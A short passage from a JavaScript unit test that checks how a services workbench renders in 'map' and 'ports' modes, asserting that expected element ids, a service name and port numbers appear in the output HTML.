  ctrl.getState().workbench.mode = 'map';
  ctrl.renderWorkbenchBody({ kind: 'services' }, wbBody);
  assert.ok(wbBody.innerHTML.includes('id="svcMapStage"'));
  assert.ok(wbBody.innerHTML.includes('pg-dev'));
  assert.ok(wbBody.innerHTML.includes(':5173'));

  ctrl.getState().workbench.mode = 'ports';
  ctrl.renderWorkbenchBody({ kind: 'services' }, wbBody);
  assert.ok(wbBody.innerHTML.includes('svc-wb-port-row'));
  assert.ok(wbBody.innerHTML.includes(':7000'));
  assert.equal(wbOpened, 0);
  ctrl.dispose();
});
